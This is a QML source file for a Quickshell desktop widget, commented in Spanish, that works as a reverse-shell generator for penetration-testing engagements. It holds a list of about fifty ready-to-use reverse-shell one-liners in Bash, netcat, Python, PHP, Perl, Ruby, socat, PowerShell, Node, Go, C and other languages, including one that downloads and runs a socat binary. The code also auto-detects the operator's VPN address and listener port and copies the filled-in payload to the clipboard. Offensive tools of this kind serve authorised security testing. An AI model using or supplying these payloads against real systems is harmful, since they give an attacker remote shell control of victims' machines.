pragma Singleton
pragma ComponentBehavior: Bound

import QtQuick
import Quickshell
import Quickshell.Io

// Generador de reverse shells (estilo revshells.com), con autodetección de
// LHOST/LPORT pensada para engagements: prioriza la IP de la VPN del trabajo
// sobre la de la red local.
Singleton {
    id: root

    property string lhost: ""
    property string lport: "4444"
    property string query: ""

    readonly property list<var> payloads: [
        { "name": "Bash -i", "tpl": "bash -i >& /dev/tcp/{IP}/{PORT} 0>&1" },
        { "name": "Bash 196", "tpl": "0<&196;exec 196<>/dev/tcp/{IP}/{PORT}; sh <&196 >&196 2>&196" },
        { "name": "Bash read line", "tpl": "exec 5<>/dev/tcp/{IP}/{PORT};cat <&5 | while read line; do \\$line 2>&5 >&5; done" },
        { "name": "Bash 5", "tpl": "bash -c 'exec 5<>/dev/tcp/{IP}/{PORT};cat <&5 | while read line; do \\$line 2>&5 >&5; done'" },
        { "name": "Bash udp", "tpl": "bash -i >& /dev/udp/{IP}/{PORT} 0>&1" },
        { "name": "sh -i", "tpl": "sh -i >& /dev/tcp/{IP}/{PORT} 0>&1" },
        { "name": "/bin/sh -i", "tpl": "/bin/sh -i >& /dev/tcp/{IP}/{PORT} 0>&1" },
        { "name": "nc mkfifo", "tpl": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {IP} {PORT} >/tmp/f" },
        { "name": "nc -e", "tpl": "nc {IP} {PORT} -e /bin/sh" },
        { "name": "nc -e bash", "tpl": "nc {IP} {PORT} -e /bin/bash" },
        { "name": "nc -c", "tpl": "nc -c /bin/sh {IP} {PORT}" },
        { "name": "nc OpenBSD", "tpl": "mkfifo /tmp/p; nc {IP} {PORT} 0</tmp/p | /bin/sh >/tmp/p 2>&1; rm /tmp/p" },
        { "name": "nc.traditional -e", "tpl": "nc.traditional {IP} {PORT} -e /bin/bash" },
        { "name": "BusyBox nc", "tpl": "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | busybox nc {IP} {PORT} > /tmp/f" },
        { "name": "ncat -e", "tpl": "ncat {IP} {PORT} -e /bin/bash" },
        { "name": "ncat mkfifo", "tpl": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|ncat {IP} {PORT} >/tmp/f" },
        { "name": "ncat udp", "tpl": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|ncat -u {IP} {PORT} >/tmp/f" },
        { "name": "Python3 pty", "tpl": "python3 -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{IP}\",{PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/bash\")'" },
        { "name": "Python3 short", "tpl": "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{IP}\",{PORT}));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/sh\")'" },
        { "name": "Python3 export", "tpl": "export RHOST=\"{IP}\";export RPORT={PORT};python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv(\"RHOST\"),int(os.getenv(\"RPORT\"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")'" },
        { "name": "Python2", "tpl": "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{IP}\",{PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"/bin/sh\")'" },
        { "name": "Python3 subprocess", "tpl": "python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"{IP}\",{PORT}));subprocess.call([\"/bin/sh\",\"-i\"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'" },
        { "name": "Python2 short", "tpl": "python -c 'import socket,os,pty;s=socket.socket();s.connect((\"{IP}\",{PORT}));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/sh\")'" },
        { "name": "PHP exec", "tpl": "php -r '\\$sock=fsockopen(\"{IP}\",{PORT});exec(\"/bin/sh -i <&3 >&3 2>&3\");'" },
        { "name": "PHP shell_exec", "tpl": "php -r '\\$sock=fsockopen(\"{IP}\",{PORT});shell_exec(\"/bin/sh -i <&3 >&3 2>&3\");'" },
        { "name": "PHP system", "tpl": "php -r '\\$sock=fsockopen(\"{IP}\",{PORT});system(\"/bin/sh -i <&3 >&3 2>&3\");'" },
        { "name": "PHP passthru", "tpl": "php -r '\\$sock=fsockopen(\"{IP}\",{PORT});passthru(\"/bin/sh -i <&3 >&3 2>&3\");'" },
        { "name": "PHP popen", "tpl": "php -r '\\$sock=fsockopen(\"{IP}\",{PORT});popen(\"/bin/sh -i <&3 >&3 2>&3\", \"r\");'" },
        { "name": "PHP proc_open", "tpl": "php -r '\\$s=fsockopen(\"{IP}\",{PORT});\\$proc=proc_open(\"/bin/sh -i\", array(0=>\\$s, 1=>\\$s, 2=>\\$s),\\$pipes);'" },
        { "name": "Perl", "tpl": "perl -e 'use Socket;\\$i=\"{IP}\";\\$p={PORT};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\\$p,inet_aton(\\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'" },
        { "name": "Perl no sh", "tpl": "perl -MIO -e '\\$p=fork;exit,if(\\$p);\\$c=new IO::Socket::INET(PeerAddr,\"{IP}:{PORT}\");STDIN->fdopen(\\$c,r);\\$~->fdopen(\\$c,w);system\\$_ while<>;'" },
        { "name": "Perl windows", "tpl": "perl -MIO -e '\\$c=new IO::Socket::INET(PeerAddr,\"{IP}:{PORT}\");STDIN->fdopen(\\$c,r);\\$~->fdopen(\\$c,w);system\\$_ while<>;'" },
        { "name": "Ruby", "tpl": "ruby -rsocket -e'f=TCPSocket.open(\"{IP}\",{PORT}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'" },
        { "name": "Ruby no sh", "tpl": "ruby -rsocket -e'exit if fork;c=TCPSocket.new(\"{IP}\",\"{PORT}\");loop{c.gets.chomp!;(exit! if \\$_==\"exit\");(\\$_=~/cd (.+)/i?(Dir.chdir(\\$1)):(IO.popen(\\$_,?r){|io|c.print io.read}))rescue c.puts \"failed: #{\\$_}\"}'" },
        { "name": "socat", "tpl": "socat TCP:{IP}:{PORT} EXEC:/bin/sh" },
        { "name": "socat tty", "tpl": "socat TCP:{IP}:{PORT} EXEC:'bash -li',pty,stderr,setsid,sigint,sane" },
        { "name": "socat (descarga)", "tpl": "wget -q https://github.com/andrew-d/static-binaries/raw/master/binaries/linux/x86_64/socat -O /tmp/socat; chmod +x /tmp/socat; /tmp/socat TCP:{IP}:{PORT} EXEC:'bash -li',pty,stderr,setsid,sigint,sane" },
        { "name": "PowerShell", "tpl": "powershell -nop -c \"\\$client = New-Object System.Net.Sockets.TCPClient('{IP}',{PORT});\\$stream = \\$client.GetStream();[byte[]]\\$bytes = 0..65535|%{0};while((\\$i = \\$stream.Read(\\$bytes, 0, \\$bytes.Length)) -ne 0){;\\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\\$bytes,0, \\$i);\\$sendback = (iex \\$data 2>&1 | Out-String );\\$sendback2 = \\$sendback + 'PS ' + (pwd).Path + '> ';\\$sendbyte = ([text.encoding]::ASCII).GetBytes(\\$sendback2);\\$stream.Write(\\$sendbyte,0,\\$sendbyte.Length);\\$stream.Flush()};\\$client.Close()\"" },
        { "name": "awk", "tpl": "awk 'BEGIN {s = \"/inet/tcp/0/{IP}/{PORT}\"; while(42) { do{ printf \"shell>\" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print \\$0 |& s; close(c); } } while(c != \"exit\") close(s); }}' /dev/null" },
        { "name": "Telnet", "tpl": "TF=\\$(mktemp -u);mkfifo \\$TF && telnet {IP} {PORT} 0<\\$TF | /bin/sh 1>\\$TF" },
        { "name": "Lua 5.1", "tpl": "lua5.1 -e 'local host, port = \"{IP}\", {PORT} local socket = require(\"socket\") local tcp = socket.tcp() local io = require(\"io\") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, \"r\") local s = f:read(\"*a\") f:close() tcp:send(s) if status == \"closed\" then break end end tcp:close()'" },
        { "name": "Node.js", "tpl": "node -e 'sh = require(\"child_process\").spawn(\"/bin/sh\");var client = new (require(\"net\").Socket)();client.connect({PORT}, \"{IP}\", function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});'" },
        { "name": "zsh", "tpl": "zsh -c 'zmodload zsh/net/tcp && ztcp {IP} {PORT} && zsh >&\\$REPLY 2>&\\$REPLY 0>&\\$REPLY'" },
        { "name": "Groovy", "tpl": "String host=\"{IP}\";int port={PORT};String cmd=\"/bin/bash\";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try{p.exitValue();break;}catch(Exception e){}};p.destroy();s.close();" },
        { "name": "Java", "tpl": "Runtime r = Runtime.getRuntime();Process p = r.exec(new String[]{\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/{IP}/{PORT};cat <&5 | while read line; do \\$line 2>&5 >&5; done\"});p.waitFor();" },
        { "name": "Golang", "tpl": "echo 'package main;import\"os/exec\";import\"net\";func main(){c,_:=net.Dial(\"tcp\",\"{IP}:{PORT}\");cmd:=exec.Command(\"/bin/sh\");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go" },
        { "name": "OpenSSL", "tpl": "mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect {IP}:{PORT} > /tmp/s; rm /tmp/s" },
        { "name": "Dart", "tpl": "import 'dart:io';import 'dart:convert';main(){Socket.connect(\"{IP}\", {PORT}).then((socket){socket.listen((data){Process.start('/bin/sh', []).then((Process process){process.stdin.writeln(new String.fromCharCodes(data).trim());process.stdout.transform(utf8.decoder).listen((output){socket.write(output);});});});});}" },
        { "name": "C", "tpl": "#include <stdio.h>\\n#include <sys/socket.h>\\n#include <netinet/in.h>\\n#include <unistd.h>\\nint main(void){int p={PORT};struct sockaddr_in r;r.sin_family=AF_INET;r.sin_port=htons(p);r.sin_addr.s_addr=inet_addr(\"{IP}\");int s=socket(AF_INET,SOCK_STREAM,0);connect(s,(struct sockaddr *)&r,sizeof(r));dup2(s,0);dup2(s,1);dup2(s,2);execve(\"/bin/sh\",NULL,NULL);return 0;}" },
        { "name": "Crystal (system)", "tpl": "crystal eval 'require \"socket\";c=TCPSocket.new(\"{IP}\",{PORT});loop{m=c.gets;break if m.nil?;system(m.to_s,output: c,error: c)}'" }
    ]

    readonly property list<var> filtered: {
        const q = query.trim().toLowerCase();
        if (q === "")
            return payloads;
        return payloads.filter(p => p.name.toLowerCase().includes(q) || p.tpl.toLowerCase().includes(q));
    }

    signal copied(string name)

    function render(tpl: string): string {
        return tpl.split("{IP}").join(lhost).split("{PORT}").join(lport);
    }

    function copyPayload(tpl: string, name: string): void {
        copyProc.stdinText = render(tpl);
        copyProc.running = true;
        root.copied(name);
    }

    // LHOST por prioridad: VPN de engagement (tun/wg) primero, luego mesh
    // (tailscale/nordlynx/proton), y como último recurso la interfaz con ruta
    // por defecto. En un pentest la IP que sirve casi nunca es la de la LAN.
    function detect(): void {
        detectProc.running = true;
    }

    Component.onCompleted: detect()

    Process {
        id: detectProc

        command: ["sh", "-c", `
            ip_on() { ip -4 -o addr show 2>/dev/null | awk -v re="$1" '$2 ~ re {print $4}' | cut -d/ -f1 | head -n1; }
            LH=$(ip_on '^(tun|wg)[0-9]+$')
            [ -z "$LH" ] && LH=$(ip_on '^(tailscale|nordlynx|proton)')
            [ -z "$LH" ] && LH=$(ip -4 -o addr show dev "$(ip route | awk '/default/{print $5; exit}')" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
            LP=$(ss -ltnp 2>/dev/null | grep -E 'nc|ncat|python|ruby' | awk '{print $4}' | sed 's/.*://' | head -n1)
            [ -z "$LP" ] && LP=4444
            printf '%s\n%s\n' "$LH" "$LP"
        `]

        stdout: StdioCollector {
            onStreamFinished: {
                const parts = text.trim().split("\n");
                if (parts.length >= 1 && parts[0])
                    root.lhost = parts[0].trim();
                if (parts.length >= 2 && parts[1])
                    root.lport = parts[1].trim();
            }
        }
    }

    Process {
        id: copyProc

        property string stdinText: ""

        command: ["wl-copy"]
        stdinEnabled: true
        onStarted: {
            write(stdinText);
            stdinEnabled = false;
        }
    }
}
